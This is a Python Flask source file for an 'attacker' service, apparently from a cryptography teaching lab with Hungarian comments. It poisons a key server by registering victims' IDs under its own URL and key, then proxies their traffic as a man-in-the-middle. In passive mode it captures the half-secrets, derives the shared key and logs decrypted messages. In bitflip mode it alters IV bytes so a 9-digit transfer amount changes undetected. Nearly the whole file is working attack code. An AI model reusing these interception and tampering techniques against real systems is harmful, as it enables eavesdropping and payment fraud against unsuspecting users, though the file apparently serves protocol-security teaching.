import base64
import json
import os
import sys
import threading

from flask import Flask, Response, jsonify, request

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))
from common import utils as u  # noqa: E402

PUBLIC_URL = os.environ.get("PUBLIC_URL", "http://localhost:9003").rstrip("/")
KEYSERVER_URL = os.environ.get("KEYSERVER_URL", "http://localhost:8000").rstrip("/")
CONTROL_TOKEN = os.environ.get("CONTROL_TOKEN", "titok")

app = Flask(__name__)
log = u.LogBook("attacker")
lock = threading.Lock()

state = {
    "keyserver": KEYSERVER_URL,
    "rsa": u.generate_keypair(),
    "mode": None,
    "victims": [],
    "real": {},
    "original_amount": None,
    "target_amount": None,
}
sessions: dict[str, dict] = {}


@app.post("/control/attack")
@u.require_token(CONTROL_TOKEN)
def control_attack():
    data = request.get_json(silent=True)
    if not isinstance(data, dict):
        return jsonify(error="bad json"), 400

    mode = data.get("mode")
    victims = data.get("victims", [])
    if mode not in ("passive", "bitflip") or len(victims) != 2:
        return jsonify(error="bad attack params"), 400

    if mode == "bitflip":
        orig, targ = data.get("original_amount", ""), data.get("target_amount", "")
        if len(orig) != 9 or len(targ) != 9:
            return jsonify(error="amounts must be 9 digits"), 400
        state["original_amount"] = orig
        state["target_amount"] = targ

    state["keyserver"] = data.get("keyserver", state["keyserver"]).rstrip("/")
    state["mode"] = mode
    state["victims"] = victims
    state["real"] = {}
    with lock:
        sessions.clear()

    # 1) Valódi rekordok lementése a felülírás ELŐTT
    for v in victims:
        entry = u.get_json(f"{state['keyserver']}/lookup/{v}", log)
        if not entry:
            return jsonify(error=f"victim {v} not found"), 400
        state["real"][v] = entry
        log.add(f"SAVED real {v}: {entry['url']}")

    # 2) KeyServer mérgezése az áldozatok neve alatt
    own_pub = u.export_pubkey(state["rsa"])
    for v in victims:
        pub = own_pub if mode == "passive" else state["real"][v]["pubkey"]
        u.post_json(
            f"{state['keyserver']}/register",
            {"client_id": v, "url": PUBLIC_URL, "pubkey": pub},
            log,
        )
        log.add(f"POISONED {v} -> {PUBLIC_URL} (mode={mode})")

    return jsonify(status="attacking"), 200


@app.get("/log")
@u.require_token(CONTROL_TOKEN)
def get_log():
    return Response(log.text(), mimetype="text/plain")


@app.post("/inbox")
def inbox():
    env = request.get_json(silent=True)
    if not isinstance(env, dict) or not {"type", "from", "to", "session_id", "payload"}.issubset(env.keys()):
        return jsonify(error="bad json"), 400
    threading.Thread(target=handle, args=(env,), daemon=True).start()
    return jsonify(status="accepted"), 202


def bitflip_amount(payload_b64: str, sid: str) -> str:
    blob = bytearray(base64.b64decode(payload_b64))
    original, target = state["original_amount"], state["target_amount"]
    offset = len("OSSZEG=")  # 7. bájttól kezdődik (az első 16 bájtos P_0 blokkban)
    for i in range(9):
        if original[i] != target[i]:
            pos = offset + i
            delta = ord(original[i]) ^ ord(target[i])
            blob[pos] ^= delta  # Az IV (C_0) azonos bájtját módosítjuk
            log.add(f"BITFLIP IV[{pos}] ^= {delta:#04x} ('{original[i]}'->'{target[i]}')", sid)
    return base64.b64encode(bytes(blob)).decode("ascii")


def handle(env: dict):
    mtype, sid = env["type"], env["session_id"]
    frm, to = env["from"], env["to"]
    target_entry = state["real"].get(to)
    if not target_entry:
        log.add(f"DROP unknown recipient {to}", sid)
        return

    with lock:
        s = sessions.setdefault(
            sid,
            {
                "initiator": None,
                "algo": None,
                "key_A": None,
                "key_B": None,
                "shared_key": None,
                "transfer_flipped": False,
            },
        )

    forwarded = dict(env)
    mode = state["mode"]
    log.add(f"INTERCEPT {mtype} {frm}->{to}", sid)

    try:
        if mtype == "hello":
            s["initiator"] = frm

        elif mtype == "ack":
            data = u.parse_b64_json(env["payload"])
            s["algo"] = data.get("chosen")
            log.add(f"CHOSEN algo: {json.dumps(s['algo'])}", sid)

        elif mtype == "halfsecret" and mode == "passive":
            secret = u.rsa_decrypt(state["rsa"], base64.b64decode(env["payload"]))
            if frm == s["initiator"]:
                s["key_A"] = secret
                log.add(f"CAPTURED key_A={secret.hex()}", sid)
            else:
                s["key_B"] = secret
                log.add(f"CAPTURED key_B={secret.hex()}", sid)

            if s["key_A"] and s["key_B"] and s["algo"]:
                s["shared_key"] = u.derive_key(s["key_A"], s["key_B"], s["algo"]["cipher"])
                log.add(f"DERIVED shared_key={s['shared_key'].hex()}", sid)

            re_enc = u.rsa_encrypt(u.import_pubkey(target_entry["pubkey"]), secret)
            forwarded["payload"] = base64.b64encode(re_enc).decode("ascii")

        elif mtype == "msg":
            if mode == "passive" and s["shared_key"] and s["algo"]:
                pt = u.decrypt_message(s["shared_key"], s["algo"], env["payload"])
                log.add(f"DECRYPTED ({frm}->{to}): {pt}", sid)
            elif mode == "bitflip" and frm == s["initiator"] and not s["transfer_flipped"]:
                s["transfer_flipped"] = True
                forwarded["payload"] = bitflip_amount(env["payload"], sid)

    except Exception as exc:
        log.add(f"ERROR in proxy ({mtype}): {exc}", sid)

    u.post_json(f"{target_entry['url'].rstrip('/')}/inbox", forwarded, log, sid)
    log.add(f"FORWARDED {mtype} -> {to}", sid)


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 9003)), threaded=True)